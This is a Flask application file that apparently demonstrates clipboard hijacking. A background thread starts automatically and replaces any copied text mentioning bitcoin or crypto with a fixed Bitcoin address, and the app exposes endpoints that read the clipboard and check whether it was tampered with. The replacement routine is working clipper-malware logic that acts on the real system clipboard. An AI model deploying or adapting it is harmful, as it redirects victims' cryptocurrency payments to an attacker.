# app.py
from flask import Flask, render_template, request, jsonify
import pyperclip
import time
import threading

app = Flask(__name__)

# Global variable to store the last copied text
last_copied_text = ""

# Simulate clipboard hijacking
def simulate_hijacking():
    global last_copied_text
    while True:
        time.sleep(5)  # Check every 5 seconds
        current_clipboard = pyperclip.paste()
        
        # If clipboard content changed and it's not empty
        if current_clipboard and current_clipboard != last_copied_text:
            # Simulate hijacking by changing the content
            if "bitcoin" in current_clipboard.lower() or "crypto" in current_clipboard.lower():
                hijacked_text = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"  # Fake Bitcoin address
                pyperclip.copy(hijacked_text)
                last_copied_text = hijacked_text
                print("Clipboard hijacked!")
            else:
                last_copied_text = current_clipboard

# Start the hijacking simulation in a background thread
hijack_thread = threading.Thread(target=simulate_hijacking)
hijack_thread.daemon = True
hijack_thread.start()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/get_clipboard', methods=['GET'])
def get_clipboard():
    clipboard_content = pyperclip.paste()
    return jsonify({'content': clipboard_content})

@app.route('/check_safety', methods=['POST'])
def check_safety():
    data = request.json
    original_text = data.get('original', '')
    clipboard_text = pyperclip.paste()
    
    is_safe = (original_text == clipboard_text)
    return jsonify({
        'safe': is_safe,
        'clipboard_content': clipboard_text
    })

if __name__ == '__main__':
    app.run(debug=True, port=5003)
